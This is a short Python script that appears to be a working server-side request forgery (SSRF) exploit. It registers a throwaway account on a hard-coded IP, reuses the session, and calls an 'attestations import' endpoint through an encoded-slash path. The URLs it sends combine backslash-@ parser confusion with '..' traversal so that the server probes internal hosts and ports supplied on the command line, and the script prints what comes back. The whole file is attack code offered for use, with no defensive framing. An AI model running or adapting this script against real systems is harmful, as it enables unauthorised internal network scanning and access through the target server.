import requests, random, json, time, sys, os
BASE='http://136.71.2.216:7000'
STATE='probe_session.json'
def new_session():
    s=requests.Session(); s.trust_env=False
    u='zham%d'%random.randint(1000000,9999999); p='Passw0rd!234'
    r=s.post(BASE+'/api/v2/register',json={'username':u,'password':p},timeout=30)
    if r.status_code!=200: raise RuntimeError('reg %s %s'%(r.status_code,r.text))
    r=s.post(BASE+'/api/v2/login',json={'username':u,'password':p},timeout=30)
    if r.status_code!=200: raise RuntimeError('login %s %s'%(r.status_code,r.text))
    json.dump({'u':u,'p':p,'cookies':s.cookies.get_dict()},open(STATE,'w'))
    return s
def get_session():
    if os.path.exists(STATE):
        d=json.load(open(STATE)); s=requests.Session(); s.trust_env=False; s.cookies.update(d['cookies']); return s
    return new_session()
def call(url,payload=None,path=None,s=None):
    if s is None: s=get_session()
    # url can be target 'http://host:port' and path appended through traversal
    if path is not None:
        target=url.rstrip('/')+'\\@registry.clearloom-attest.example/..'+path
    else:
        target=url
    r=s.post(BASE+'/api/v2/operator%2fattestations%2fimport',json={'url':target,'payload':payload or {}},timeout=25)
    return r
if __name__=='__main__':
    hosts=sys.argv[1].split(','); ports=[int(x) for x in sys.argv[2].split(',')]; path=sys.argv[3] if len(sys.argv)>3 else '/'
    s=get_session()
    for h in hosts:
        for p in ports:
            try:
                r=call(f'http://{h}:{p}',path=path,s=s)
                j=r.json(); st=j.get('status_code'); resp=j.get('registry_response')
                if r.status_code==200:
                    print(f'{h}:{p} {st} {str(resp)[:180]}')
                else:
                    print(f'{h}:{p} outer={r.status_code} {r.text[:100]}')
            except Exception as e:
                print(f'{h}:{p} ERR {type(e).__name__}')
